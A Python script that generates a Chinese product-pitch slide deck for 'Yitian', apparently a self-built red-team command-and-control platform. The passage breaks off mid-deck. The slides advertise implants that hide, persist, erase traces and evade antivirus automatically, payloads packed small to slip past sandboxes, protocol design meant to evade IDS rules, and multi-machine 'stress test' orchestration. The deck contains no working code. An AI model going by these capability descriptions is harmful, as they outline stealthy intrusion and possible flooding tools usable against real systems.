# -*- coding: utf-8 -*-
"""生成《倚天剑 · Yitian》产品介绍 PPT —— 全项目唯一的一份对外材料。

内容取向
    一份文档同时满足两种听众：
      对外 —— 讲价值、讲差异、讲数据，给决策者与客户看
      对内 —— 保留架构、模块构成、缺陷修复与验证矩阵，给接手代码的人看
    原先拆成「产品介绍」与「项目详解」两份，重复页达 20 组且数据各自漂移，
    合并为一份后只有一个数据源，改一次就全对。

设计取向
    * 深色 + 金色单主色，只用一个强调色，避免花哨
    * 渐变底 + 径向光晕 + 描边卡片，靠光影做层次而不是靠加边框
    * 每章一张过渡页（巨号章节号），控制叙事节奏
    * 关键数字放大到 40pt 以上，一眼能记住
    * 全篇手工排版，不套模板

产出
    docs/倚天剑-产品介绍.pptx
"""
import os
import sys

from lxml import etree
from pptx import Presentation
from pptx.dml.color import RGBColor
from pptx.enum.shapes import MSO_SHAPE
from pptx.enum.text import MSO_ANCHOR, PP_ALIGN
from pptx.oxml.ns import qn
from pptx.util import Inches, Pt

sys.stdout.reconfigure(encoding="utf-8")

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT_DIR = os.path.join(ROOT, "docs")
OUT = os.path.join(OUT_DIR, "倚天剑-产品介绍.pptx")

# ------------------------------------------------------------------ 配色 --
BG_HEX = "080B10"
BG = RGBColor(0x08, 0x0B, 0x10)
PANEL = RGBColor(0x14, 0x1B, 0x24)
PANEL2 = RGBColor(0x18, 0x21, 0x2C)
LINE = RGBColor(0x24, 0x2E, 0x3B)
GOLD = RGBColor(0xE8, 0xB8, 0x4B)
GOLD_HEX = "E8B84B"
MINT = RGBColor(0x4E, 0xC9, 0xB0)
MINT_HEX = "4EC9B0"
RED = RGBColor(0xE0, 0x5C, 0x5C)
RED_HEX = "E05C5C"
TEXT = RGBColor(0xE6, 0xED, 0xF3)
SUB = RGBColor(0x8B, 0x9B, 0xAE)
DIM = RGBColor(0x5C, 0x6B, 0x7D)
BLUE = RGBColor(0x7A, 0xA2, 0xF7)
PURPLE = RGBColor(0xC7, 0x9A, 0xF0)

FONT = "微软雅黑"
MONO = "Consolas"

W, H = 13.333, 7.5
M = 0.72          # 左右页边距
TOP = 1.72        # 正文起始 y
BOT = 6.86        # 正文安全下界

# 实测规模（tools/_stat.py 输出，2026-12 清理后）
# 口径：排除 docs / __pycache__ / .venv / 一次性脚本，只算真正交付的代码
N_LINES = "39,383"
N_FILES = "75"
N_CS = "15,152"
N_SERVER = "10,695"
N_TOOLS = "2,976"
N_IMPLANT = "2,863"
N_CONSOLE = "2,988"
N_JAVA = "2,280"
N_TESTS = "11/11"
N_TEST_LINES = "1,542"
N_COMMON = "876"
# 载荷体积（tests/test_cs_build.py 实测）
EXE_PLAIN = "287 KB"
EXE_PACK = "127 KB"


# ---------------------------------------------------------------- 底层工具 --
def _ea(run, name):
    """给 run 补东亚 / 复杂文种字体。

    python-pptx 的 font.name 只写 <a:latin>，中文会退回主题字体，
    在没装「等线」的机器上变宋体，标题立刻垮掉。必须显式写 a:ea。
    """
    rPr = run._r.get_or_add_rPr()
    for tag in ("a:ea", "a:cs"):
        el = rPr.find(qn(tag))
        if el is None:
            el = etree.SubElement(rPr, qn(tag))
        el.set("typeface", name)


def put_text(shape, text, size=14, color=TEXT, bold=False, font=FONT,
             align=PP_ALIGN.LEFT, anchor=MSO_ANCHOR.TOP, spacing=1.25):
    tf = shape.text_frame
    tf.word_wrap = True
    tf.vertical_anchor = anchor
    tf.margin_left = tf.margin_right = 0
    tf.margin_top = tf.margin_bottom = 0
    for i, ln in enumerate(text.split("\n")):
        p = tf.paragraphs[0] if i == 0 else tf.add_paragraph()
        p.alignment = align
        p.line_spacing = spacing
        r = p.add_run()
        r.text = ln
        r.font.size = Pt(size)
        r.font.bold = bold
        r.font.name = font
        r.font.color.rgb = color
        _ea(r, font)
    return tf


def textbox(slide, l, t, w, h, text, **kw):
    tb = slide.shapes.add_textbox(Inches(l), Inches(t), Inches(w), Inches(h))
    put_text(tb, text, **kw)
    return tb


def _fill_slot(spPr, node):
    """把填充节点插到 a:ln 之前。

    OOXML 的 spPr 子元素顺序是强约束的（xfrm → prstGeom → 填充 → a:ln），
    顺序错了 PowerPoint 会直接报「需要修复」并拒绝打开。
    """
    for tag in ("a:noFill", "a:solidFill", "a:gradFill", "a:blipFill",
                "a:pattFill", "a:grpFill"):
        for el in spPr.findall(qn(tag)):
            spPr.remove(el)
    ln = spPr.find(qn("a:ln"))
    if ln is not None:
        ln.addprevious(node)
    else:
        spPr.append(node)


def _clr(parent, hexv, alpha=None):
    c = etree.SubElement(parent, qn("a:srgbClr"))
    c.set("val", hexv)
    if alpha is not None:
        a = etree.SubElement(c, qn("a:alpha"))
        a.set("val", str(int(alpha * 1000)))
    return c


def grad_fill(shape, stops, ang=90.0, radial=False):
    """渐变填充。stops: [(pos 0-100, 'RRGGBB', alpha 0-100 或 None)]"""
    spPr = shape._element.spPr
    grad = etree.Element(qn("a:gradFill"))
    grad.set("rotWithShape", "1")
    lst = etree.SubElement(grad, qn("a:gsLst"))
    for pos, hexv, alpha in stops:
        gs = etree.SubElement(lst, qn("a:gs"))
        gs.set("pos", str(int(pos * 1000)))
        _clr(gs, hexv, alpha)
    if radial:
        path = etree.SubElement(grad, qn("a:path"))
        path.set("path", "circle")
        f = etree.SubElement(path, qn("a:fillToRect"))
        for k in ("l", "t", "r", "b"):
            f.set(k, "50000")
    else:
        lin = etree.SubElement(grad, qn("a:lin"))
        lin.set("ang", str(int(ang * 60000)))
        lin.set("scaled", "0")
    _fill_slot(spPr, grad)


def solid_fill(shape, hexv, alpha=None):
    spPr = shape._element.spPr
    sf = etree.Element(qn("a:solidFill"))
    _clr(sf, hexv, alpha)
    _fill_slot(spPr, sf)


def rect(slide, l, t, w, h, fill=None, line=None, radius=None, lw=0.75,
         grad=None, grad_ang=90.0):
    """矩形 / 圆角矩形。

    fill 传 RGBColor 走纯色；grad 传 stops 列表走渐变（渐变优先）。
    """
    shp = slide.shapes.add_shape(
        MSO_SHAPE.ROUNDED_RECTANGLE if radius else MSO_SHAPE.RECTANGLE,
        Inches(l), Inches(t), Inches(w), Inches(h))
    if radius:
        try:
            shp.adjustments[0] = radius
        except Exception:
            pass
    if grad is not None:
        grad_fill(shp, grad, ang=grad_ang)
    elif fill is None:
        shp.fill.background()
    else:
        shp.fill.solid()
        shp.fill.fore_color.rgb = fill
    if line is None:
        shp.line.fill.background()
    else:
        shp.line.color.rgb = line
        shp.line.width = Pt(lw)
    shp.shadow.inherit = False
    shp.text_frame.word_wrap = True
    return shp


def glow(slide, cx, cy, r, hexv=GOLD_HEX, alpha=22):
    """径向光晕：中心半透明、边缘全透明的大圆，做环境光。"""
    shp = slide.shapes.add_shape(MSO_SHAPE.OVAL, Inches(cx - r), Inches(cy - r),
                                 Inches(r * 2), Inches(r * 2))
    grad_fill(shp, [(0, hexv, alpha), (55, hexv, int(alpha * 0.35)),
                    (100, hexv, 0)], radial=True)
    shp.line.fill.background()
    shp.shadow.inherit = False
    return shp


def new_slide(prs, ang=115.0, tint=None, lights=()):
    """整页底：渐变 + 可选光晕。

    ang 控制渐变方向，tint 是渐变尾部的色（None 用深蓝黑），
    lights 是 [(cx, cy, r, hex, alpha)] 光晕列表。
    """
    s = prs.slides.add_slide(prs.slide_layouts[6])
    bg = rect(s, 0, 0, W, H,
              grad=[(0, "0B1018", None), (55, "0A0E14", None),
                    (100, tint or "141008", None)], grad_ang=ang)
    for cx, cy, r, hexv, a in lights:
        glow(s, cx, cy, r, hexv, a)
    return s


def head(slide, no, title, sub="", accent=GOLD):
    """页眉：编号 + 主标题 + 副标题 + 分隔线。

    纵向预算（英寸）：
        0.52 编号 / 0.74 标题(25pt) / 1.22 副标题 / 1.52 分隔线 / 正文 1.70 起
    标题框高度必须 ≥ 一行 25pt 的实际行高（约 0.43），否则 PowerPoint
    会把溢出部分画到框外压住副标题 —— 几何检查发现不了，只有真渲染能看见。
    """
    rect(slide, M, 0.60, 0.055, 0.58, fill=accent)
    # 编号框必须够宽：部分页编号带中文说明（「WHY / 为什么需要它」），
    # 宽度不足会折行，第二行直接压到标题上。
    textbox(slide, M + 0.20, 0.50, 4.6, 0.26, no, size=11.5, color=accent, bold=True)
    textbox(slide, M + 0.20, 0.74, 11.2, 0.46, title, size=25, color=TEXT, bold=True)
    if sub:
        textbox(slide, M + 0.20, 1.22, 11.4, 0.24, sub, size=12, color=SUB)
    rect(slide, M, 1.52, W - 2 * M, 0.012, fill=LINE)


def footer(slide, idx, tag="倚天剑 · Yitian　|　红队作战平台"):
    rect(slide, M, H - 0.52, W - 2 * M, 0.01, fill=LINE)
    textbox(slide, M, H - 0.44, 7.0, 0.26, tag, size=9.5, color=DIM)
    textbox(slide, W - M - 1.2, H - 0.44, 1.2, 0.26, "%02d" % idx,
            size=9.5, color=DIM, align=PP_ALIGN.RIGHT)


def bullets(slide, items, l, t, w, h, size=13.5, gap=7, mark_color=GOLD):
    """手写项目符号。

    不用段落级 bullet：深色底上默认圆点颜色来自主题，要么看不见要么过亮。
    这里用带色字符 + 两个 run 精确控制。
    """
    tb = slide.shapes.add_textbox(Inches(l), Inches(t), Inches(w), Inches(h))
    tf = tb.text_frame
    tf.word_wrap = True
    tf.margin_left = tf.margin_right = 0
    tf.margin_top = tf.margin_bottom = 0
    first = True
    for it in items:
        if isinstance(it, str):
            lvl, txt, col = 0, it, TEXT
        else:
            lvl = it[0]
            txt = it[1]
            col = it[2] if len(it) > 2 else TEXT
        p = tf.paragraphs[0] if first else tf.add_paragraph()
        first = False
        p.line_spacing = 1.3
        p.space_before = Pt(0 if p is tf.paragraphs[0] else gap)
        mark = "▍ " if lvl == 0 else "· "
        r0 = p.add_run()
        r0.text = ("    " * lvl) + mark
        r0.font.size = Pt(size)
        r0.font.name = FONT
        r0.font.color.rgb = mark_color if lvl == 0 else DIM
        _ea(r0, FONT)
        r1 = p.add_run()
        r1.text = txt
        r1.font.size = Pt(size if lvl == 0 else size - 0.8)
        r1.font.name = FONT
        r1.font.color.rgb = col
        _ea(r1, FONT)
    return tb


def table(slide, headers, rows, l, t, w, cw=None, rh=0.33, hh=0.40,
          fs=10.8, fsh=10.8, cell_colors=None, head_colors=None):
    """无边框深色表格。

    去掉 tableStyleId 是关键：默认样式带浅色描边和白色首行，
    在深色底上会突兀地出现一条白线。
    cell_colors: {(row, col): RGBColor} 精确染色，用于能力矩阵的 ●○—
    """
    n, m = len(rows) + 1, len(headers)
    gf = slide.shapes.add_table(n, m, Inches(l), Inches(t), Inches(w),
                                Inches(hh + rh * len(rows)))
    tbl = gf.table
    tblPr = tbl._tbl.tblPr
    for el in tblPr.findall(qn("a:tableStyleId")):
        tblPr.remove(el)
    tbl.first_row = False
    tbl.horz_banding = False
    if cw:
        for i, c in enumerate(cw):
            tbl.columns[i].width = Inches(c)
    tbl.rows[0].height = Inches(hh)
    for i in range(len(rows)):
        tbl.rows[i + 1].height = Inches(rh)

    def cell_fill(cell, rgb):
        cell.fill.solid()
        cell.fill.fore_color.rgb = rgb

    for j, htxt in enumerate(headers):
        c = tbl.cell(0, j)
        cell_fill(c, PANEL2)
        c.vertical_anchor = MSO_ANCHOR.MIDDLE
        c.margin_left = c.margin_right = Inches(0.09)
        c.margin_top = c.margin_bottom = Inches(0.02)
        tf = c.text_frame
        tf.word_wrap = True
        p = tf.paragraphs[0]
        r = p.add_run()
        r.text = htxt
        r.font.size = Pt(fsh)
        r.font.bold = True
        r.font.name = FONT
        r.font.color.rgb = (head_colors or {}).get(j, GOLD)
        _ea(r, FONT)

    for i, row in enumerate(rows):
        base = PANEL if i % 2 == 0 else BG
        for j, val in enumerate(row):
            c = tbl.cell(i + 1, j)
            cell_fill(c, base)
            c.vertical_anchor = MSO_ANCHOR.MIDDLE
            c.margin_left = c.margin_right = Inches(0.09)
            c.margin_top = c.margin_bottom = Inches(0.02)
            tf = c.text_frame
            tf.word_wrap = True
            p = tf.paragraphs[0]
            r = p.add_run()
            r.text = str(val)
            r.font.size = Pt(fs)
            r.font.name = FONT
            if (cell_colors or {}).get((i, j)) is not None:
                r.font.color.rgb = cell_colors[(i, j)]
                r.font.bold = True
            elif j == 0:
                r.font.bold = True
                r.font.color.rgb = TEXT
            else:
                r.font.color.rgb = SUB
            _ea(r, FONT)
    return gf


def kpi(slide, items, t=1.72, h=1.10, num_size=34, accent=GOLD):
    """一排大数字卡片。items: [(数字, 单位, 说明)]"""
    n = len(items)
    gap = 0.16
    w = (W - 2 * M - gap * (n - 1)) / n
    for i, it in enumerate(items):
        big, unit, cap = it if len(it) == 3 else (it[0], "", it[1])
        x = M + i * (w + gap)
        rect(slide, x, t, w, h, line=LINE, radius=0.09,
             grad=[(0, "171F2A", None), (100, "0C1218", None)])
        textbox(slide, x + 0.20, t + 0.10, w - 0.30, h * 0.56, big,
                size=num_size, color=accent, bold=True)
        if unit:
            textbox(slide, x + 0.20, t + h * 0.60, w - 0.30, 0.24, unit,
                    size=10.5, color=accent)
            textbox(slide, x + 0.20, t + h * 0.78, w - 0.30, 0.24, cap,
                    size=10.0, color=SUB)
        else:
            textbox(slide, x + 0.20, t + h * 0.66, w - 0.30, 0.26, cap,
                    size=10.5, color=SUB)


def card(slide, l, t, w, h, title, desc="", accent=GOLD, radius=0.07,
         title_size=12.5, desc_size=10.2, body=None):
    """渐变底 + 描边卡片。body 是可选的多行正文（替代 desc）。"""
    rect(slide, l, t, w, h, line=LINE, radius=radius, lw=0.9,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    rect(slide, l, t, 0.05, h, fill=accent)
    textbox(slide, l + 0.24, t + 0.14, w - 0.42, 0.30, title,
            size=title_size, color=TEXT, bold=True)
    if body:
        textbox(slide, l + 0.24, t + 0.52, w - 0.44, h - 0.64, body,
                size=desc_size, color=SUB, spacing=1.4)
    elif desc:
        textbox(slide, l + 0.24, t + 0.50, w - 0.44, h - 0.60, desc,
                size=desc_size, color=SUB, spacing=1.38)


def code_block(slide, l, t, w, h, lines, size=10.2):
    box = rect(slide, l, t, w, h, line=LINE, radius=0.05,
               grad=[(0, "070A0E", None), (100, "0A0F15", None)])
    tf = box.text_frame
    tf.word_wrap = True
    tf.vertical_anchor = MSO_ANCHOR.MIDDLE
    tf.margin_left = Inches(0.16)
    tf.margin_right = Inches(0.14)
    tf.margin_top = tf.margin_bottom = Inches(0.08)
    for i, ln in enumerate(lines):
        p = tf.paragraphs[0] if i == 0 else tf.add_paragraph()
        p.line_spacing = 1.28
        # 必须显式左对齐：形状的段落对齐默认继承主题，圆角矩形里表现为居中
        p.alignment = PP_ALIGN.LEFT
        r = p.add_run()
        r.text = ln
        r.font.size = Pt(size)
        r.font.name = MONO
        r.font.color.rgb = DIM if ln.strip().startswith("#") else MINT
        _ea(r, MONO)
    return box


def chain(slide, steps, t, h=0.95, accent=GOLD):
    """横向箭头链。steps: [(序号, 名称, 说明)]"""
    n = len(steps)
    gap = 0.14
    w = (W - 2 * M - gap * (n - 1)) / n
    for i, (no, name, desc) in enumerate(steps):
        x = M + i * (w + gap)
        kind = MSO_SHAPE.PENTAGON if i == 0 else MSO_SHAPE.CHEVRON
        ch = slide.shapes.add_shape(kind, Inches(x), Inches(t), Inches(w), Inches(h))
        grad_fill(ch, [(0, "1C2632", None), (100, "111820", None)], ang=0)
        ch.line.color.rgb = accent
        ch.line.width = Pt(0.9)
        ch.shadow.inherit = False
        ch.text_frame.word_wrap = True
        ch.text_frame.margin_left = Inches(0.20)
        ch.text_frame.margin_right = Inches(0.12)
        put_text(ch, no + "  " + name, size=11.8, color=TEXT, bold=True,
                 align=PP_ALIGN.CENTER, anchor=MSO_ANCHOR.MIDDLE)
        if desc:
            textbox(slide, x + 0.10, t + h + 0.14, w - 0.20, 0.62, desc,
                    size=9.4, color=SUB, spacing=1.32)


def note(slide, text):
    slide.notes_slide.notes_text_frame.text = text


# ------------------------------------------------------------------ 开始 --
prs = Presentation()
prs.slide_width = Inches(W)
prs.slide_height = Inches(H)
# 封面算第 1 页。从 0 起算会让每页页码差一，现场翻页直接翻错。
idx = 1


def page(no, title, sub="", accent=GOLD, **kw):
    global idx
    idx += 1
    s = new_slide(prs, **kw)
    head(s, no, title, sub, accent)
    footer(s, idx)
    return s


def chapter(no, title, sub, accent=GOLD, accent_hex=GOLD_HEX):
    """章节过渡页：巨号章节号做背景，前景放标题。

    产品材料必须靠这种留白页换气，否则连续 30 页信息密度会把听众压死。
    """
    global idx
    idx += 1
    s = new_slide(prs, ang=120.0, tint="0F1512",
                  lights=[(10.6, 1.2, 3.6, accent_hex, 16)])
    # 巨号数字是背景装饰，必须留足行高：120pt × 1.35 ≈ 2.25 英寸，
    # 框从 1.28 起、高 2.34，底部落在 3.62，标题 3.86 才不会压字。
    textbox(s, 0.88, 1.28, 6.2, 2.34, no, size=120,
            color=RGBColor(0x1E, 0x2A, 0x36), bold=True, spacing=1.0)
    rect(s, 0.95, 3.86, 0.055, 1.04, fill=accent)
    textbox(s, 1.16, 3.84, 8.0, 0.80, title, size=38, color=TEXT, bold=True)
    textbox(s, 1.18, 4.70, 8.6, 0.34, sub, size=14, color=SUB)
    bar = rect(s, 1.18, 5.24, 2.60, 0.045,
               grad=[(0, accent_hex, None), (100, accent_hex, 0)], grad_ang=0)
    footer(s, idx)
    return s


# ============================================================ 01 封面 ====
s = new_slide(prs, ang=118.0, tint="171008",
              lights=[(10.4, 0.9, 3.9, GOLD_HEX, 26),
                      (12.8, 6.0, 2.9, GOLD_HEX, 15),
                      (0.6, 7.0, 2.4, MINT_HEX, 10)])

textbox(s, M, 1.34, 9.0, 0.30, "RED TEAM  ·  COMMAND & CONTROL", size=11.5, color=GOLD)
rect(s, M, 1.72, 0.06, 1.30, fill=GOLD)
textbox(s, M + 0.28, 1.66, 9.6, 1.02, "倚天剑  Yitian", size=54, color=TEXT, bold=True)
textbox(s, M + 0.30, 2.78, 9.8, 0.42, "从载荷到控制台，全部自己写", size=19, color=SUB)

rect(s, M + 0.30, 3.42, 5.4, 0.014, fill=LINE)
textbox(s, M + 0.30, 3.62, 8.4, 0.86,
        "四轨载荷　·　十九种投递形态　·　四种传输通道\n"
        "SOCKS5 跳板　·　六种压测打法　·　编译期自动运维",
        size=13.5, color=SUB, spacing=1.55)

# 玻璃质感主数据卡
gc = rect(s, M + 0.30, 4.78, 6.10, 1.34, radius=0.06, line=GOLD, lw=1.0,
          grad=[(0, "1A222D", None), (100, "0D1319", None)])
textbox(s, M + 0.56, 4.94, 5.4, 0.50, N_LINES + " 行　·　" + N_FILES + " 个文件",
        size=24, color=GOLD, bold=True)
textbox(s, M + 0.58, 5.52, 5.4, 0.30, "零第三方依赖　·　纯 Python 标准库落地",
        size=11.5, color=SUB)

# 右下角状态
textbox(s, W - M - 3.4, 5.02, 3.4, 0.28, "构建状态", size=10, color=DIM, align=PP_ALIGN.RIGHT)
textbox(s, W - M - 3.4, 5.30, 3.4, 0.32, N_TESTS + " 测试通过", size=15, color=MINT,
        bold=True, align=PP_ALIGN.RIGHT)
textbox(s, W - M - 3.4, 5.66, 3.4, 0.28, "服务端 active + enabled", size=10,
        color=DIM, align=PP_ALIGN.RIGHT)

textbox(s, M, 6.72, 8.0, 0.28, "2026-12　·　v1.0　·　内部产品材料",
        size=9.5, color=DIM)
note(s, "开场不要自我介绍。第一句直接给定位：\n"
        "「这是一套从载荷到控制台全部自己写、零第三方依赖的红队作战平台。」\n"
        "然后指一下中间那行数字——3.9 万行、75 个文件，不是拼装出来的东西。")

# ======================================================= 02 价值主张 ====
idx += 1
s = new_slide(prs, ang=112.0, tint="12100A",
              lights=[(11.6, 2.2, 3.4, GOLD_HEX, 14)])
footer(s, idx)

textbox(s, M, 1.16, 6.0, 0.28, "OUR POSITION　·　一句话说清", size=11, color=GOLD)
textbox(s, M, 1.56, 11.4, 1.60,
        "不是又一个 C2 轮子，\n是一套开箱即用的完整作战平台",
        size=40, color=TEXT, bold=True, spacing=1.30)
rect(s, M, 3.34, 4.8, 0.014, fill=LINE)

three = [
    ("自研", "3.9 万行代码里没有一行是调商业 C2 的 SDK",
     "协议、加密、载荷、控制台、投递全部自己实现"),
    ("零依赖", "服务端与载荷都不需要装任何第三方库",
     "部署等于拷文件，目标机不需要 Python 环境"),
    ("全自动", "上线即自动隐藏、持久化、反取证、上报",
     "操作员一条命令都不用敲，减少误操作空间"),
]
for i, (name, l1, l2) in enumerate(three):
    x = M + i * 4.06
    rect(s, x, 3.66, 3.84, 1.86, radius=0.06, line=LINE,
         grad=[(0, "161E29", None), (100, "0D1319", None)])
    rect(s, x, 3.66, 3.84, 0.045,
         grad=[(0, GOLD_HEX, None), (100, GOLD_HEX, 0)], grad_ang=0)
    textbox(s, x + 0.26, 3.86, 3.4, 0.40, name, size=19, color=GOLD, bold=True)
    textbox(s, x + 0.26, 4.34, 3.34, 0.56, l1, size=10.6, color=TEXT, spacing=1.35)
    textbox(s, x + 0.26, 4.96, 3.34, 0.48, l2, size=9.8, color=SUB, spacing=1.35)

textbox(s, M, 5.84, 11.4, 0.34,
        "三句话记住它：自己写的、装不坏的、不用人管的。",
        size=15, color=SUB)
note(s, "这页只讲三件事，不要展开。\n"
        "自研 / 零依赖 / 全自动 —— 这三个词分别对应后面三章的技术细节。\n"
        "听众如果只记住一页，就记住这页。")

# ========================================================== 03 痛点 ====
s = page("WHY　/　为什么需要它", "现有方案的四道坎",
         "商业 C2 贵且特征被写烂，开源 C2 运维重、载荷大、上线后还得手工收拾")

pains = [
    ("授权成本高", "商业 C2",
     "Cobalt Strike 单席位年费上万，团队规模一上来就是六位数；\n更麻烦的是它的 4 字节长度 + 明文校验和分帧早被各家 IDS 写进规则库。",
     "协议层换成「长度 + AEAD 密文」，无明文魔数"),
    ("运维太重", "开源 C2",
     "Mythic 每种 C2 profile 一个容器，一套环境要编排十几个服务；\nSliver 每颗植入体都带完整 X.509 证书链，样本体积与部署复杂度双高。",
     "进程内「传输插件」抽象，零容器；植入体只带 32 字节公钥"),
    ("载荷大、特征明显", "载荷工程",
     "PyInstaller 打出来 10MB+，一落地就被沙箱盯上；\nGo 编译产物同样 3~8MB，静态特征稳定，改一次要重编整条链。",
     "C# 轨 132KB 单文件，Python 轨 74KB zipapp"),
    ("上线后还得手工敲", "作业流程",
     "隐藏、持久化、免杀、反取证全靠操作员记命令，漏一条就留痕；\n新人不熟，老手换台机器又要重新想一遍。",
     "全部编译期写死，上线自动执行，help 里删掉这些命令"),
]
for i, (title, tag, pain, ans) in enumerate(pains):
    col, row = i % 2, i // 2
    x = M + col * 6.02
    y = 1.86 + row * 2.42
    rect(s, x, y, 5.80, 2.20, radius=0.06, line=LINE,
         grad=[(0, "161E29", None), (100, "0C1218", None)])
    textbox(s, x + 0.26, y + 0.16, 3.6, 0.32, title, size=14.5, color=TEXT, bold=True)
    textbox(s, x + 4.10, y + 0.19, 1.50, 0.26, tag, size=9.2, color=DIM,
            align=PP_ALIGN.RIGHT)
    textbox(s, x + 0.26, y + 0.58, 5.28, 0.86, pain, size=10.0, color=SUB, spacing=1.38)
    rect(s, x + 0.26, y + 1.50, 5.28, 0.010, fill=LINE)
    textbox(s, x + 0.26, y + 1.60, 0.20, 0.26, "▸", size=11, color=MINT)
    textbox(s, x + 0.50, y + 1.60, 5.02, 0.50, ans, size=10.0, color=MINT, spacing=1.32)
note(s, "讲痛点的时候每一格都是「别人的问题 → 我们的做法」，不要只说问题。\n"
        "右上角那个小标签（商业 C2 / 开源 C2 / 载荷工程 / 作业流程）是用来给听众分类的。")

# ========================================================== 04 全景 ====
s = page("AGENDA　/　全篇结构", "五个部分，从「是什么」讲到「怎么落地」",
         "技术硬货都在 02 和 03，时间紧就重点看这两章")
toc = [
    ("01", "产品定位", "价值主张 · 差异化对标 · 能力全景", GOLD),
    ("02", "技术底座", "五层架构 · 协议栈 · 加密握手 · 四种传输", MINT),
    ("03", "载荷体系", "四轨载荷 · 免杀纵深 · 自动运维 · 持久化自愈", GOLD),
    ("04", "投递与作业", "十九种投递 · Web 控制台 · SOCKS5 跳板 · 压测编排", BLUE),
    ("05", "落地保障", "验证矩阵 · 部署运维 · 已知边界 · 演进路线", PURPLE),
]
for i, (no, name, desc, col) in enumerate(toc):
    y = 1.82 + i * 0.98
    rect(s, M, y, W - 2 * M, 0.84, radius=0.05, line=LINE,
         grad=[(0, "151D27", None), (100, "0C1218", None)])
    rect(s, M, y, 0.05, 0.84, fill=col)
    textbox(s, M + 0.28, y + 0.20, 0.80, 0.40, no, size=21, color=col, bold=True)
    textbox(s, M + 1.22, y + 0.22, 3.0, 0.36, name, size=16, color=TEXT, bold=True)
    textbox(s, M + 4.40, y + 0.26, 7.0, 0.30, desc, size=11.2, color=SUB)
note(s, "目录不要逐条念。只说结构逻辑：从「是什么」到「怎么实现」，最后落到「怎么保证质量」。\n"
        "然后直接翻到 01。")

# ==================================================== 05 章节 01 ====
chapter("01", "产品定位", "它是什么　·　和谁比　·　强在哪", GOLD, GOLD_HEX)

# ====================================================== 06 是什么 ====
s = page("01 / 定位", "它是什么",
         "一套从载荷到控制台全部自研、纯标准库落地的红队作战平台")

kpi(s, [("4", "轨", "载荷体系"), ("19", "种", "投递形态"),
        ("7", "个", "能力包"), ("6", "种", "压测打法"),
        ("4", "种", "传输通道"), ("2", "种", "会话模式")], t=TOP, h=1.06)

bullets(s, [
    (0, "对标 Cobalt Strike 的 teamserver / client 分离，但拒绝它的老式明文分帧"),
    (1, "4 字节长度 + 校验和那一套，流量特征早被各家 IDS 收录，等于自带指纹"),
    (0, "对标 Sliver 的现代密码学，但拒绝它的证书链负担"),
    (1, "Sliver 用 mTLS，每颗植入体都要带完整 X.509 证书链；这里植入体只带 32 字节公钥"),
    (0, "对标 Havoc 的信令设计，但拒绝它的硬编码密钥"),
    (1, "Havoc 的 Demon 把 AES 密钥写死在样本里，样本一被逆出即全盘失守"),
    (0, "对标 Mythic 的可扩展性，但拒绝它的容器化运维"),
    (1, "Mythic 每种 C2 profile 一个容器；这里用进程内「传输插件」抽象，零容器"),
], M, 3.06, W - 2 * M, 3.60, size=12.8, gap=6)
note(s, "这页的核心是「取长补短」四个字。每一条都先说学谁、再说为什么不照抄，\n"
        "听众能立刻感受到设计判断力，而不是「又抄了一个 C2」。")

# ====================================================== 06b 代码规模 ====
s = page("01 / 定位", "代码规模与分布",
         "总计 " + N_LINES + " 行；" + N_FILES + " 个源文件，从服务端一路写到前端")

rows = [
    ["C# 载荷源码", N_CS, "16 个 .cs，编译进单个 exe"],
    ["server 服务端", N_SERVER, "监听器 / 注册表 / API / 构建器 / 投递"],
    ["console.html 前端", N_CONSOLE, "单文件，零外部依赖，不打包"],
    ["tools 运维脚本", N_TOOLS, "部署、热更、回归、诊断"],
    ["implant Python 载荷", N_IMPLANT, "agent.py + ops.py"],
    ["Java 安卓载荷", N_JAVA, "8 个 .java，javac→d8→apksigner"],
    ["tests 测试", N_TEST_LINES, "11 个测试套件"],
    ["common 协议层", N_COMMON, "加密 / 编解码 / 分帧 / 配置"],
]
table(s, ["模块", "行数", "说明"], rows, M, TOP - 0.06, 8.4,
      cw=[2.45, 1.15, 4.8], rh=0.44, fs=11.2, fsh=10.6)

card = rect(s, 9.50, TOP - 0.06, W - M - 9.50, 4.40, fill=PANEL, line=LINE, radius=0.06)
textbox(s, 9.72, TOP + 0.14, 2.86, 0.3, "为什么值得看", size=12.5, color=GOLD, bold=True)
bullets(s, [
    "3.9 万行里没有一行是调商业 C2 的 SDK",
    "服务端零第三方依赖，纯 Python 标准库",
    "前端单文件，不引 React / 不打包",
    "载荷侧只有 C# 与 Python，都是系统自带运行时",
    "代码量与「能不能跑起来」无关 —— 全量测试 " + N_TESTS + " 通过",
], 9.72, TOP + 0.54, 2.82, 3.55, size=10.4, gap=8)
note(s, "如果时间紧，这页只讲右下角那五条。规模只是引子，重点是「无外部依赖」。")

# ====================================================== 07 差异化 ====
s = page("01 / 定位", "和主流方案比，差在哪",
         "五个维度逐项对照，每一项都是「要么自己有、要么不依赖外部」")

rows = [
    ["授权与成本", "单席位年费上万", "开源", "开源", "开源", "自研 · 无授权费"],
    ["部署形态", "单个 teamserver", "单二进制", "单二进制", "容器编排", "单进程 + 拷文件"],
    ["加密方案", "AES-CBC + 明文校验和", "mTLS 证书链", "硬编码 AES 密钥", "AEAD 可配", "ChaCha20-Poly1305 · 双向独立密钥"],
    ["植入体体积", "数百 KB（反射加载）", "3~8 MB（Go）", "数百 KB", "按语言", EXE_PACK + "（C# 加壳）/ 74 KB（Linux）"],
    ["投递形态", "依赖外部工具链", "需自备", "需自备", "需自备", "内置 19 种，可视化生成"],
    ["跳板", "SOCKS4a 需插件", "内置", "内置", "需插件", "内置 SOCKS5 · RFC 1929 认证"],
    ["多机压测编排", "无", "无", "无", "无", "内置 6 种打法，一键同时下发"],
    ["移动端载荷", "无", "有（需重编）", "无", "有", "APK 轨，javac→d8→apksigner 全链"],
]
table(s, ["维度", "Cobalt Strike", "Sliver", "Havoc", "Mythic", "倚天剑"],
      rows, M, TOP - 0.06, W - 2 * M,
      cw=[1.72, 2.24, 1.86, 1.72, 1.62, 3.60], rh=0.50, hh=0.38,
      fs=9.8, fsh=10.2,
      head_colors={5: GOLD, 0: SUB},
      cell_colors={(i, 5): MINT for i in range(8)})

textbox(s, M, 6.24, W - 2 * M, 0.50,
        "结论：不是每一项都最强，但没有任何一项需要外挂 —— 这是「开箱即用」和「拼装」的区别。",
        size=11.5, color=GOLD, bold=True)
note(s, "这张表是产品材料的核心页。讲的时候不要逐行念，挑三行讲：\n"
        "① 加密方案 —— 别人的老问题是明文特征和硬编码密钥；\n"
        "② 投递形态 —— 别人要自备工具链，这里内置 19 种可视化生成；\n"
